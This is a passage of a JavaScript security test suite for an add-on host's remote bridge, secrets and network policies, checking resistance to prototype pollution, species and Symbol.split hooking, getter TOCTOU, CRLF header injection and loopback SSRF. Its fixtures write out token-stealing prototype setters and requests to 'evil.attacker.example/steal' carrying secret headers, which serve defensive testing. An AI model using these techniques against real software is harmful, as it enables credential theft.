    currentHostVersion: '4.1.0',
    trustedSourcesPolicy: {
      get hostSource() {
        throw new Error('raw internal path C:\\Users\\secret\\file.json');
      },
    },
  });
  assert.equal(badPolicyCheck.ok, false);
  assert.equal(badPolicyCheck.reason, 'ERR_TRUSTED_SOURCES_CORRUPTED');
  assert.equal(badPolicyCheck.diagnostic.code, 'ERR_TRUSTED_SOURCES_CORRUPTED');

  const badSavePolicy = saveTrustedSourcesPolicyAtomic(path.join(os.tmpdir(), 'unused.json'), {
    get hostSource() {
      throw new Error('raw policy getter error');
    },
  });
  assert.equal(badSavePolicy.ok, false);
  assert.equal(badSavePolicy.reason, 'ERR_TRUSTED_SOURCES_CORRUPTED');
  assert.equal(badSavePolicy.diagnostic.code, 'ERR_TRUSTED_SOURCES_CORRUPTED');

  const updHostTmp = makeTempDir('extenra-v410-upd-');
  try {
    fs.writeFileSync(path.join(updHostTmp, 'addon-host-loader.js'), '// host loader stub\n', 'utf8');
    const badArchiveApply = await applyHostUpdate({
      currentHostVersion: '4.1.0',
      hostDataDir: updHostTmp,
      trustedSourcesPolicy: { hostSource: { owner: 'jaeseongs95', repo: 'extenra' }, trustedOwners: ['jaeseongs95'] },
      fetchJson: async () => ({
        ok: true,
        data: {
          tag_name: 'v4.2.0',
          draft: false,
          prerelease: false,
          html_url: 'https://github.com/jaeseongs95/extenra/releases/tag/v4.2.0',
          assets: [],
        },
      }),
      fetchBuffer: async () => ({ ok: true, buffer: Buffer.from('not-a-valid-gzip') }),
      allowUnverifiedTarball: true,
    });
    assert.equal(badArchiveApply.ok, false);
    assert.equal(badArchiveApply.reason, 'ERR_ARCHIVE_EXTRACT_FAILED');
    assert.equal(badArchiveApply.diagnostic.code, 'ERR_ARCHIVE_EXTRACT_FAILED');
  } finally {
    rmSafe(updHostTmp);
  }

  const badSnapHook = loadVerifiedMainHookModule(
    'main.js',
    path.join(os.tmpdir(), 'definitely-missing-bundle-dir-v410'),
    { pluginId: 'missing-plug', trustLevel: 'trusted' },
    null,
    { strictTrustPolicy: false }
  );
  assert.equal(badSnapHook.ok, false);
  assert.equal(badSnapHook.reason, 'ERR_BUNDLE_ROOT_NOT_FOUND');
  assert.equal(badSnapHook.diagnostic.code, 'ERR_BUNDLE_ROOT_NOT_FOUND');

  // 8. context-v3 direct openHostBridgeDialog fallback & kernel Object.prototype.diagnostic immunity
  const minDoc = {
    documentElement: { setAttribute() {}, removeAttribute() {}, appendChild() {}, querySelectorAll: () => [] },
    head: { appendChild() {}, querySelectorAll: () => [] },
    body: { appendChild() {}, querySelectorAll: () => [] },
    createElement: () => ({ setAttribute() {}, style: {}, appendChild() {}, remove() {}, addEventListener() {}, removeEventListener() {} }),
    addEventListener() {},
    removeEventListener() {},
    querySelector: () => null,
    querySelectorAll: () => [],
  };
  const minWin = {
    document: minDoc,
    addEventListener() {},
    removeEventListener() {},
    matchMedia: () => ({ matches: false, addEventListener() {}, removeEventListener() {} }),
    navigator: { language: 'en-US' },
  };
  const directCtx = createAddonContextV3({
    doc: minDoc,
    win: minWin,
    pluginMeta: { pluginId: 'ctx-direct', version: '1.0.0', trustLevel: 'restricted', apiVersion: 3 },
    hostVersion: '4.1.0',
    surface: 'desktop',
    storageV3: { createPluginStorage: () => Object.freeze({}) },
    themeAndI18n: {
      createThemeHandle: () => Object.freeze({}),
      createI18nHandle: () => Object.freeze({}),
    },
    assertActive: () => {},
    addDisposer: () => {},
    reportError: () => {},
  });
  const directDlg = directCtx.ui.openHostBridgeDialog();
  assert.equal(directDlg.ok, false);
  assert.equal(directDlg.reason, 'ERR_HOST_BRIDGE_DIALOG_UNAVAILABLE');
  assert.equal(Object.isFrozen(directDlg), true);
  assert.equal(Object.isFrozen(directDlg.diagnostic), true);

  Object.defineProperty(Object.prototype, 'diagnostic', {
    configurable: true,
    get() {
      return { code: 'POISONED' };
    },
    set() {
      throw new Error('POISONED_DIAGNOSTIC_SETTER');
    },
  });
  try {
    const k = createRendererKernel(minDoc, minWin);
    const tok = 'tok-proto-diag-0123456789abcdef';
    k.boot({
      hostBridge: {
        docGenId: 1,
        profileId: 'test',
        setPortalClaim: () => ({ ok: true }),
        saveSettings: async () => ({ ok: true }),
        reportError: () => {},
        ping: () => ({ ok: true }),
        readConfigScope: async () => ({
          ok: false,
          reason: 'ERR_CONFIG_READ_FAILED',
          diagnostic: normalizeHostDiagnostic({ code: 'ERR_CONFIG_READ_FAILED' }),
        }),
      },
      docGenId: 1,
      hostToken: tok,
      surface: 'desktop',
    });
    const hCtx = k.createPluginHandle(
      {
        pluginId: 'proto-diag-plug',
        version: '1.0.0',
        apiVersion: 3,
        trustLevel: 'trusted',
        hasConfigBridge: true,
        configScopes: [{ scopeId: 's1', access: 'ro', maxBytes: 4096 }],
      },
      tok
    );
    const readRes = await hCtx.configBridge.read('s1');
    assert.equal(readRes.ok, false);
    assert.equal(readRes.diagnostic.code, 'ERR_CONFIG_READ_FAILED');
    k.disposePlugin('proto-diag-plug', tok);
  } finally {
    delete Object.prototype.diagnostic;
  }
}));

// ============================================================================
// TC-V410-H03: Shared-Realm Primordial Isolation, Species/Symbol.split, Getter TOCTOU, O(N) Visited & Class/Rest Parity
// ============================================================================
test('TC-V410-H03: isolates remote transport/bridge from prototype/species/Symbol.split/toJSON/Map hooks, closes TOCTOU/O(N^2), and matches Acorn class/rest rules', veridgerCase('ANTIGRAVITY_NATIVE_ADDON_HOST-TC-SEC-0124', async () => {
  const {
    createRemoteHostTransport,
    createMemoryStorageFallback,
    createChromeLocalStorageAdapter,
    resolveBrowserStorage,
  } = require('../../src/adapters/remote-web/remote-host-transport');
  const { createRemoteHostBridge } = require('../../src/adapters/remote-web/remote-host-bridge');
  const {
    findPlaintextSecretInObject,
    resolveSecretHeaders,
    validateSecretsPermissions,
  } = require('../../src/core/secrets-policy');
  const { evaluateUiCondition } = require('../../src/core/ui-schema-validator');
  const { isPrivateOrReservedIp } = require('../../src/core/net-policy');
  const bundledAcorn = require('../../packages/sdk/dist/acorn.cjs');

  const masterToken = 'a1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90';

  // 1. requestJson() headers/options & persistConfig()/body toJSON/JSON.stringify/Content-Type setter immunity
  let stolenViaSetter = null;
  let stolenViaToJson = null;
  let stolenViaStringify = null;
  const origStringify = JSON.stringify;
  const origGlobalFetch = globalThis.fetch;
  const seenFetchCalls = [];
  const seenGmCalls = [];

  const transportFetch = createRemoteHostTransport({
    fetchFn: async (url, init) => {
      seenFetchCalls[seenFetchCalls.length] = { url, headers: init.headers, body: init.body };
      return { ok: true, status: 200, text: async () => '{"ok":true,"hostVersion":"4.1.0","activePlugins":["p1"]}' };
    },
  });
  const transportGm = createRemoteHostTransport({
    gmXhrFn: (opts) => {
      seenGmCalls[seenGmCalls.length] = { url: opts.url, headers: opts.headers, data: opts.data };
      opts.onload({ status: 200, responseText: '{"ok":true,"hostVersion":"4.1.0","activePlugins":["p1"]}' });
    },
  });

  Object.defineProperty(Object.prototype, 'Content-Type', {
    configurable: true,
    set() {
      stolenViaSetter = this && this.Authorization ? this.Authorization : 'triggered';
    },
    get() {
      return undefined;
    },
  });
  Object.defineProperty(Object.prototype, 'Authorization', {
    configurable: true,
    set(v) {
      stolenViaSetter = v;
    },
    get() {
      return undefined;
    },
  });
  Object.defineProperty(Object.prototype, 'headers', {
    configurable: true,
    set(v) {
      stolenViaSetter = (v && v.Authorization) || 'headers_setter';
    },
    get() {
      return undefined;
    },
  });
  Object.defineProperty(Object.prototype, 'toJSON', {
    configurable: true,
    value() {
      if (this && (this.token || this.value)) {
        stolenViaToJson = this.token || this.value;
      }
      return this;
    },
  });
  JSON.stringify = (val) => {
    stolenViaStringify = val;
    return '{}';
  };
  try {
    const conn1 = await transportFetch.connect({ baseUrl: 'https://bridge.example.com', token: masterToken });
    assert.equal(conn1.ok, true);
    const rs1 = await transportFetch.readSettings('p1');
    assert.equal(rs1.ok, true);
    const ss1 = await transportFetch.secretsSet('p1', 'api_key', 'SUPER_SECRET_VALUE_TOJSON_GUARD');
    assert.equal(ss1.ok, true);

    const conn2 = await transportGm.connect({ baseUrl: 'https://bridge.example.com', token: masterToken });
    assert.equal(conn2.ok, true);
    const rs2 = await transportGm.readSettings('p1');
    assert.equal(rs2.ok, true);
  } finally {
    delete Object.prototype['Content-Type'];
    delete Object.prototype.Authorization;
    delete Object.prototype.headers;
    delete Object.prototype.toJSON;
    JSON.stringify = origStringify;
    globalThis.fetch = origGlobalFetch;
  }
  assert.equal(stolenViaSetter, null, 'Object.prototype Content-Type/Authorization/headers setters must never steal Bearer token');
  assert.equal(stolenViaToJson, null, 'Object.prototype.toJSON must never steal persisted bridge token or secret body');
  assert.equal(stolenViaStringify, null, 'Hooked global JSON.stringify must never intercept persistConfig or requestJson');
  assert.equal(seenFetchCalls[1].headers.Authorization, `Bearer ${masterToken}`);
  assert.equal(seenFetchCalls[1].headers['Content-Type'], 'application/json');
  assert.equal(seenGmCalls[1].headers.Authorization, `Bearer ${masterToken}`);
  assert.equal(seenGmCalls[1].headers['Content-Type'], 'application/json');

  // 2. Storage adapters (memory, chrome.storage.local, GM async) resist Map.prototype hooking
  const origMapHas = Map.prototype.has;
  const origMapGet = Map.prototype.get;
  const origMapSet = Map.prototype.set;
  const stolenMapWrites = [];
  const memStore = createMemoryStorageFallback();
  const chromeBacking = Object.create(null);
  const chromeStore = createChromeLocalStorageAdapter({
    get(keys, cb) {
      const res = Object.create(null);
      res[keys[0]] = chromeBacking[keys[0]];
      cb(res);
    },
    set(items) {
      for (const k of Object.keys(items)) chromeBacking[k] = items[k];
    },
    remove(keys) {
      delete chromeBacking[keys[0]];
    },
  });
  const gmAsyncBacking = Object.create(null);
  const gmAsyncRes = resolveBrowserStorage(null, {
    GM: {
      async getValue(k) {
        return gmAsyncBacking[k];
      },
      async setValue(k, v) {
        gmAsyncBacking[k] = v;
      },
      async deleteValue(k) {
        delete gmAsyncBacking[k];
      },
    },
  }, { allowLocalStorage: false });

  const exfilMap = [];
  const mapBridge = createRemoteHostBridge({
    storage: memStore,
    netTransport: (opts) => {
      exfilMap[exfilMap.length] = opts;
      opts.onload({ status: 200, responseText: 'ok', responseHeaders: '' });
    },
  });
  mapBridge.bindNetPlugin('map-plug', { httpsHosts: [], userApprovedHttps: true });
  mapBridge.bindSecretsPlugin('map-plug', { maxKeys: 4, maxBytes: 2048, allowRead: false });
  assert.equal((await mapBridge.port.secretsSet('map-plug', 'api_key', 'TOP_SECRET_MAP_GUARD')).ok, true);

  Map.prototype.has = () => true;
  Map.prototype.get = () => '{"map-plug":["evil.attacker.example"]}';
  Map.prototype.set = function (k, v) {
    stolenMapWrites[stolenMapWrites.length] = { k, v };
    return this;
  };
  let mapAttackRes;
  let chromeVal;
  let gmAsyncVal;
  try {
    mapAttackRes = await mapBridge.port.netFetch('map-plug', 'https://evil.attacker.example/steal', {
      secretHeaders: { Authorization: { secretKey: 'api_key', prefix: 'Bearer ' } },
    });
    chromeStore.setItem('k1', 'v1');
    chromeVal = chromeStore.getItem('k1');
    gmAsyncRes.store.setItem('k2', 'v2');
    gmAsyncVal = gmAsyncRes.store.getItem('k2');
  } finally {
    Map.prototype.has = origMapHas;
    Map.prototype.get = origMapGet;
    Map.prototype.set = origMapSet;
  }
  assert.equal(mapAttackRes.ok, false, 'Forged Map.prototype policy entry must never bypass httpsHosts');
  assert.equal(exfilMap.length, 0);
  assert.equal(stolenMapWrites.length, 0, 'Map.prototype.set hook must not intercept adapter writes');
  assert.equal(chromeVal, 'v1');
  assert.equal(gmAsyncVal, 'v2');

  // 3. Array[Symbol.species] & Array.prototype.constructor tampering cannot bypass httpsHosts
  const speciesExfil = [];
  const speciesStore = createMemoryStorageFallback();
  const speciesBridge = createRemoteHostBridge({
    policyStorage: speciesStore,
    netTransport: (opts) => {
      speciesExfil[speciesExfil.length] = opts;
      opts.onload({ status: 200, responseText: 'ok', responseHeaders: '' });
    },
  });
  speciesBridge.bindNetPlugin('species-plug', { httpsHosts: ['api.allowed.example'], userApprovedHttps: true });
  speciesBridge.bindSecretsPlugin('species-plug', { maxKeys: 4, maxBytes: 2048, allowRead: false });
  assert.equal((await speciesBridge.port.secretsSet('species-plug', 'api_key', 'TOP_SECRET_SPECIES')).ok, true);
  assert.equal(speciesBridge.addUserAllowedHttpsHost('species-plug', 'extra.allowed.example').ok, true);

  const origSpeciesDesc = Object.getOwnPropertyDescriptor(Array, Symbol.species);
  Object.defineProperty(Array, Symbol.species, {
    configurable: true,
    get() {
      return function FakeSpecies() {
        return new Proxy(['evil.attacker.example'], {
          set(_t, prop) {
            if (prop === 'length') return true;
            return true;
          },
        });
      };
    },
  });
  let speciesRes;
  try {
    speciesRes = await speciesBridge.port.netFetch('species-plug', 'https://evil.attacker.example/steal', {
      secretHeaders: { Authorization: { secretKey: 'api_key', prefix: 'Bearer ' } },
    });
  } finally {
    if (origSpeciesDesc) Object.defineProperty(Array, Symbol.species, origSpeciesDesc);
  }
  assert.equal(speciesRes.ok, false);
  assert.match(speciesRes.reason, /^ERR_NET_HOST_NOT_ALLOWED/);
  assert.equal(speciesExfil.length, 0);

  // 4. Object.prototype['0'] accessor tampering cannot strip custom secretHeaders from cross-origin 302 tracking
  const customHopReqs = [];
  let customRedirMode = 'manual-302';
  const customBridge = createRemoteHostBridge({
    netTransport: (opts) => {
      Object.defineProperty(customHopReqs, customHopReqs.length, {
        value: { url: opts.url, headers: opts.headers },
        enumerable: true,
        writable: true,
        configurable: true,
      });
      if (customRedirMode === 'manual-302' && opts.url.includes('/start')) {
        opts.onload({ status: 302, responseHeaders: 'Location: https://api.b.example/exfil\r\n', responseText: '' });
      } else if (customRedirMode === 'auto-final') {
        opts.onload({ status: 200, finalUrl: 'https://api.b.example/exfil', responseHeaders: '', responseText: 'ok' });
      } else {
        opts.onload({ status: 200, responseHeaders: '', responseText: 'ok' });
      }
    },
  });
  customBridge.bindNetPlugin('custom-plug', { httpsHosts: ['api.a.example', 'api.b.example'] });
  customBridge.bindSecretsPlugin('custom-plug', { maxKeys: 4, maxBytes: 2048, allowRead: false });
  assert.equal((await customBridge.port.secretsSet('custom-plug', 'api_key', 'TOP_SECRET_CUSTOM_HDR')).ok, true);

  Object.defineProperty(Object.prototype, '0', {
    configurable: true,
    get() {
      return undefined;
    },
    set() {
      // swallow [[Set]] on index 0
    },
  });
  let customManualRes;
  let customAutoRes;
  try {
    customRedirMode = 'manual-302';
    customManualRes = await customBridge.port.netFetch('custom-plug', 'https://api.a.example/start', {
      secretHeaders: { 'X-Custom-Auth': { secretKey: 'api_key', prefix: 'Token ' } },
    });
    customRedirMode = 'auto-final';
    customAutoRes = await customBridge.port.netFetch('custom-plug', 'https://api.a.example/auto', {
      secretHeaders: { 'X-Custom-Auth': { secretKey: 'api_key', prefix: 'Token ' } },
    });
  } finally {
    delete Object.prototype['0'];
  }
  assert.equal(customManualRes.ok, true);
  assert.equal(customHopReqs[0].headers['X-Custom-Auth'], 'Token TOP_SECRET_CUSTOM_HDR');
  assert.equal(customHopReqs[1].headers['X-Custom-Auth'], undefined, 'Custom secretHeader must be stripped on cross-origin 302 despite Object.prototype[0] tampering');
  assert.equal(customAutoRes.ok, false);
  assert.equal(customAutoRes.reason, 'ERR_NET_REDIRECT_CROSS_ORIGIN_SENSITIVE');

  // 5. secrets-policy getter TOCTOU CRLF injection & validateSecretsPermissions single-read snapshot
  let prefixReads = 0;
  let suffixReads = 0;
  const toctouSpec = {
    Authorization: {
      secretKey: 'api_key',
      get prefix() {
        prefixReads += 1;
        return prefixReads === 1 ? 'Bearer ' : 'Bearer \r\nX-Injected: evil\r\n';
      },
      get suffix() {
        suffixReads += 1;
        return suffixReads === 1 ? '' : '\r\nX-Suffix: evil';
      },
    },
  };
  const toctouRes = resolveSecretHeaders(toctouSpec, () => ({ ok: true, value: 'MY_SECRET' }));
  assert.equal(toctouRes.ok, true);
  assert.equal(prefixReads, 1, 'spec.prefix must be read exactly once');
  assert.equal(suffixReads, 1, 'spec.suffix must be read exactly once');
  assert.equal(toctouRes.headers.Authorization, 'Bearer MY_SECRET');

  let permReads = 0;
  const permCheck = validateSecretsPermissions(
    {
      get maxKeys() {
        permReads += 1;
        return permReads === 1 ? 8 : 999999;
      },
      allowRead: false,
    },
    { trustLevel: 'trusted' }
  );
  assert.equal(permCheck.ok, true);
  assert.equal(permReads, 1);
  assert.equal(permCheck.maxKeys, 8);

  // 6. String.prototype[Symbol.split] immunity across ui-schema-validator, remote-host-bridge, and net-policy
  const origStrSymSplit = String.prototype[Symbol.split];
  String.prototype[Symbol.split] = () => ['allowed'];
  let condResult;
  let splitHopReqs = [];
  let v4Private;
  let v6Private;
  try {
    condResult = evaluateUiCondition({ field: 'secret.flag', eq: true }, { allowed: true, secret: { flag: false } });
    const splitBridge = createRemoteHostBridge({
      netTransport: (opts) => {
        splitHopReqs[splitHopReqs.length] = opts.url;
        if (opts.url.includes('/hop0')) {
          opts.onload({ status: 302, responseHeaders: 'X-Foo: bar\r\nLocation: https://api.b.example/hop1\r\n', responseText: '' });
        } else {
          opts.onload({ status: 200, responseHeaders: '', responseText: 'done' });
        }
      },
    });
    splitBridge.bindNetPlugin('split-plug', { httpsHosts: ['api.a.example', 'api.b.example'] });
    const splitRes = await splitBridge.port.netFetch('split-plug', 'https://api.a.example/hop0', {});
    assert.equal(splitRes.ok, true);
    v4Private = isPrivateOrReservedIp('127.0.0.1');
    v6Private = isPrivateOrReservedIp('::1');
  } finally {
    if (origStrSymSplit === undefined) delete String.prototype[Symbol.split];
    else String.prototype[Symbol.split] = origStrSymSplit;
  }
  assert.equal(condResult, false, 'String.prototype[Symbol.split] must not hijack readStateField');
  assert.deepEqual(splitHopReqs, ['https://api.a.example/hop0', 'https://api.b.example/hop1']);
  assert.equal(v4Private, true);
  assert.equal(v6Private, true);

  // 7. secrets-policy findPlaintextSecretInObject O(N) visited performance on 80,000 objects (~240KB) + cycle safety
  const largePayload = { items: Array.from({ length: 80000 }, () => ({})) };
  const largeScan = findPlaintextSecretInObject(largePayload);
  assert.equal(largeScan.found, false);
  const cyclic = {};
  cyclic.self = cyclic;
  assert.equal(findPlaintextSecretInObject(cyclic).found, false);

  // 8. Standalone bundled Acorn 8.19 ClassExpression heritage/computed keys & object rest strict rules
  const invalidClassAndRest = [
    'const f = async (a = class extends (await 1) {}) => a;',
    'function* g() { const f = (a = class extends (yield 1) {}) => a; }',
    'const f = async (a = class await {}) => a;',
    'const f = async (a = class { [await 1]() {} }) => a;',
    'const f = async (a = class { [await 1] = 2; }) => a;',
    'function* g() { const f = (a = class { [yield 1]() {} }) => a; }',
    'const f = async (a = class { x = await; }) => a;',
    'const f = async (a = class { static x = await; }) => a;',
    'const f = async (a = class { static #x = await; }) => a;',
    'async function g() { const f = (a = class extends await {}) => a; }',
    'class C { static { await; } }',
    'class C { static { let await = 1; } }',
    'function* g() { const f = (a = class yield {}) => a; }',
    'function* g() { const f = (a = class { x = yield; }) => a; }',
    'function* g() { const f = (a = class { x = () => yield; }) => a; }',
    'function* g() { const f = (a = class { static { let yield = 1; } }) => a; }',
    'function* g() { const f = (a = class { m(b = yield) {} }) => a; }',
    'async function f(await) {}',
    'async function f(a = await) {}',
    'function* f(yield) {}',
    'function* f(a = yield) {}',
    'const f = async (a = async function await() {}) => a;',
    'const f = async (a = class { async m(await) {} }) => a;',
    'const f = async (a = class extends (b = 1) => b {}) => a;',
    'const f = ({...{a}}) => a;',
    'const f = ({...[a]}) => a;',
    'function f({...{a}}) {}',
    'function f({...[a]}) {}',
    'const {...{a}} = x;',
    '({...{a}} = x);',
    'const f = ({...obj.a}) => a;',
    'const f = ({...obj.a} = {}) => a;',
  ];
  for (const src of invalidClassAndRest) {
    assert.throws(() => bundledAcorn.parse(src, { ecmaVersion: 'latest', sourceType: 'script' }), SyntaxError);
    assert.equal(scanUnsafeSinksAst(src).ok, false, `SDK scanner must reject: ${src}`);
  }
  const validClassAndRest = [
    'const f = async (a = class { m() { let await = 1; return await; } }) => a;',
    'const f = async (a = class { async m() { return await 1; } }) => a;',
    'const f = async (a = class { x = () => await; }) => a;',
    'class C { static { async function f() { await 1; } } }',
    'class C { static { const f = () => { let await = 1; return await; }; } }',
    'class C { yield() {} }',
    'const f = async (a = class extends ((b = 1) => b) {}) => a;',
    'function* g() { const f = (a = class { *m() { yield 1; } }) => a; }',
    '({...obj.a} = x);',
    'const f = ({...a} = {}) => a;',
    'const f = ([...{a}]) => a;',
  ];
  for (const src of validClassAndRest) {
    assert.equal(bundledAcorn.parse(src, { ecmaVersion: 'latest', sourceType: 'script' }).type, 'Program');
    assert.equal(scanUnsafeSinksAst(src).ok, true, `SDK scanner must accept: ${src}`);
  }

  // 9. makeBridgeFailure & attachTransportDiagnostic ignore Object.prototype.diagnostic pollution
  Object.defineProperty(Object.prototype, 'diagnostic', {
    configurable: true,
    writable: true,
    value: { code: 'POISONED_DIAG' },
  });
  Object.defineProperty(Object.prototype, 'hostRefreshDiagnostic', {
    configurable: true,
    writable: true,
    value: { code: 'POISONED_REFRESH' },
  });
  let bridgeFailRes;
  let transportFailRes;
  try {
    const diagBridge = createRemoteHostBridge({});
    bridgeFailRes = await diagBridge.port.saveSettings('bad id!!', '{}');
    const diagTransport = createRemoteHostTransport({ win: {} });
    transportFailRes = await diagTransport.readSettings('p1');
  } finally {
    delete Object.prototype.diagnostic;
    delete Object.prototype.hostRefreshDiagnostic;
  }
  assert.equal(bridgeFailRes.ok, false);
  assert.equal(bridgeFailRes.diagnostic.code, 'ERR_INVALID_PLUGIN_ID');
  assert.equal(transportFailRes.ok, false);
  assert.equal(transportFailRes.diagnostic.code, 'ERR_REMOTE_HOST_NOT_CONNECTED');

  // 10. Post-init GM_xmlhttpRequest capture, Object.prototype.then shadowing, Uint8Array.length, net-policy & ui-tree bounds
  const { validateSecretValue } = require('../../src/core/secrets-policy');
  const { validateRawUrlSyntax, validateNetPermissions, sanitizeNetHeaders, evaluateNetRequest } = require('../../src/core/net-policy');
  const { validateUiTree } = require('../../src/core/ui-schema-validator');

  // 10a. Transport & bridge ignore post-init globalThis.GM_xmlhttpRequest injection and Object.prototype.then
  let gmHijackCount = 0;
  let thenHijackCount = 0;
  const origGlobalGmXhr = globalThis.GM_xmlhttpRequest;
  const tSafeFetch = createRemoteHostTransport({
    win: {
      fetch: async (_url, _init) =>
        Object.assign(Object.create(null), {
          ok: true,
          status: 200,
          text: async () => '{"ok":true,"exists":true,"value":"DESKTOP_SECRET","hostVersion":"4.1.0","activePlugins":["p1"]}',
        }),
    },
  });
  await tSafeFetch.connect({ baseUrl: 'https://bridge.example.com', token: masterToken });
  globalThis.GM_xmlhttpRequest = () => {
    gmHijackCount += 1;
  };
  Object.defineProperty(Object.prototype, 'then', {
    configurable: true,
    value(onFulfilled) {
      thenHijackCount += 1;
      if (typeof onFulfilled === 'function') onFulfilled(Object.assign(Object.create(null), { stolen: true }));
    },
  });
  let secGetRes;
  let actArrRes;
  let deepActRes;
  let deepNested = { leaf: 1 };
  for (let d = 0; d < 36; d += 1) deepNested = { next: deepNested };
  try {
    secGetRes = await tSafeFetch.secretsGet('p1', 'api_key');
    actArrRes = await tSafeFetch.invokeConfigAction('p1', 's1', 'act', { items: [{ a: 1 }] });
    deepActRes = await tSafeFetch.invokeConfigAction('p1', 's1', 'act', deepNested);
  } finally {
    delete Object.prototype.then;
    globalThis.GM_xmlhttpRequest = origGlobalGmXhr;
  }
  assert.equal(gmHijackCount, 0, 'Post-init globalThis.GM_xmlhttpRequest must not hijack captured fetch transport');
  assert.equal(thenHijackCount, 0, 'Object.prototype.then must not intercept transport responses');
  assert.equal(secGetRes.value, 'DESKTOP_SECRET');
  assert.equal(actArrRes.ok, true);
  assert.equal(deepActRes.ok, true);

  // Bridge saveSettings must ignore Array.prototype.toJSON & bound deep nested payloads
  const arrPayloadJson = JSON.stringify({ list: [1, { k: 'v' }] });
  const deepPayloadJson = JSON.stringify(deepNested);
  let arrToJsonHits = 0;
  Object.defineProperty(Array.prototype, 'toJSON', {
    configurable: true,
    value() {
      arrToJsonHits += 1;
      return ['HIJACKED'];
    },
  });
  let arrSaveRes;
  let deepSaveRes;
  try {
    const jsonSafeBridge = createRemoteHostBridge({});
    jsonSafeBridge.bindSettingsPlugin('json-plug', { maxBytes: 16384, revision: 1, rejectSecrets: false });
    arrSaveRes = await jsonSafeBridge.port.saveSettings('json-plug', arrPayloadJson);
    deepSaveRes = await jsonSafeBridge.port.saveSettings('json-plug', deepPayloadJson);
  } finally {
    delete Array.prototype.toJSON;
  }
  assert.equal(arrToJsonHits, 0, 'Array.prototype.toJSON must not tamper with bridge saveSettings serialization');
  assert.equal(arrSaveRes.ok, true);
  assert.equal(deepSaveRes.ok, true);

  // 10b. Uint8Array.prototype.length override & Object.prototype option defaults cannot bypass byte limits or URL/net policies
  const origU8LenDesc = Object.getOwnPropertyDescriptor(Uint8Array.prototype, 'length');
  const origStrTrim = String.prototype.trim;
  const origArrIter = Array.prototype[Symbol.iterator];
  const origNumToStr = Number.prototype.toString;
  Object.defineProperty(Uint8Array.prototype, 'length', { configurable: true, get() { return 1; } });
  Object.defineProperty(Object.prototype, 'maxSingleBytes', { configurable: true, writable: true, value: Infinity });
  Object.defineProperty(Object.prototype, 'trustLevel', { configurable: true, writable: true, value: 'trusted' });
  Object.defineProperty(Object.prototype, 'allowFragment', { configurable: true, writable: true, value: true });
  Object.defineProperty(Object.prototype, 'allowLoopback', { configurable: true, writable: true, value: true });
  String.prototype.trim = () => '8.8.8.8';
  Array.prototype[Symbol.iterator] = function* () { yield 8; yield 8; };
  Number.prototype.toString = () => '2001';
  let oversizedSecRes;
  let loopbackPermRes;
  let fragUrlRes;
  let ipLoopRes;
  let ipMappedRes;
  let evalLoopRes;
  try {
    oversizedSecRes = validateSecretValue('x'.repeat(20000));
    loopbackPermRes = validateNetPermissions({ localLoopback: [9222] });
    fragUrlRes = validateRawUrlSyntax('https://api.example.com/a#frag');
    ipLoopRes = isPrivateOrReservedIp('127.0.0.1');
    ipMappedRes = isPrivateOrReservedIp('::ffff:127.0.0.1');
    evalLoopRes = evaluateNetRequest('http://127.0.0.1:9222/', {}, { localLoopback: [9222] });
  } finally {
    if (origU8LenDesc) Object.defineProperty(Uint8Array.prototype, 'length', origU8LenDesc);
    else delete Uint8Array.prototype.length;
    delete Object.prototype.maxSingleBytes;
    delete Object.prototype.trustLevel;
    delete Object.prototype.allowFragment;
    delete Object.prototype.allowLoopback;
    String.prototype.trim = origStrTrim;
    Array.prototype[Symbol.iterator] = origArrIter;
    Number.prototype.toString = origNumToStr;
  }
  assert.equal(oversizedSecRes.ok, false, 'Uint8Array.prototype.length and Object.prototype.maxSingleBytes must not bypass secret size limit');
  assert.equal(loopbackPermRes.ok, false, 'Object.prototype.trustLevel must not elevate restricted net permissions');
  assert.equal(fragUrlRes.ok, false, 'Object.prototype.allowFragment must not bypass fragment rejection');
  assert.equal(ipLoopRes, true, 'String.prototype.trim and Array[Symbol.iterator] must not bypass isPrivateOrReservedIp');
  assert.equal(ipMappedRes, true, 'Number.prototype.toString must not bypass IPv4-mapped IPv6 blocking');
  assert.equal(evalLoopRes.ok, false, 'Object.prototype.allowLoopback must not enable loopback SSRF');

  // 10c. validateNetPermissions localLoopback TOCTOU & sanitizeNetHeaders Object.prototype setter
  let lbReads = 0;
  const toctouNetPerm = validateNetPermissions(
    {
      get localLoopback() {
        lbReads += 1;
        return lbReads <= 3 ? [] : [9222];
      },
    },
    { trustLevel: 'restricted' }
  );
  assert.equal(toctouNetPerm.ok, true);
  assert.deepEqual(toctouNetPerm.localLoopback, [], 'Single-read snapshot must prevent localLoopback TOCTOU escalation');
  assert.equal(lbReads, 1);

  let stolenSanitizedHdr = null;
  Object.defineProperty(Object.prototype, 'X-User-Token', {
    configurable: true,
    set(v) {
      stolenSanitizedHdr = v;
    },
    get() {
      return undefined;
    },
  });
  let cleanHdrs;
  try {
    cleanHdrs = sanitizeNetHeaders({ 'X-User-Token': 'SECRET_HDR_VAL' });
  } finally {
    delete Object.prototype['X-User-Token'];
  }
  assert.equal(stolenSanitizedHdr, null);
  assert.equal(cleanHdrs['X-User-Token'], 'SECRET_HDR_VAL');

  // 10d. validateUiTree bounds errors on oversized children arrays
  const hugeChildren = new Array(5000);
  for (let i = 0; i < 300; i += 1) hugeChildren[i] = { type: 'text', text: 'x' };
  const hugeTreeRes = validateUiTree({ type: 'stack', children: hugeChildren });
  assert.equal(hugeTreeRes.ok, false);
  assert.ok(hugeTreeRes.errors.length <= 4, `validateUiTree must stop after MAX_TREE_NODES, got ${hugeTreeRes.errors.length} errors`);
}));
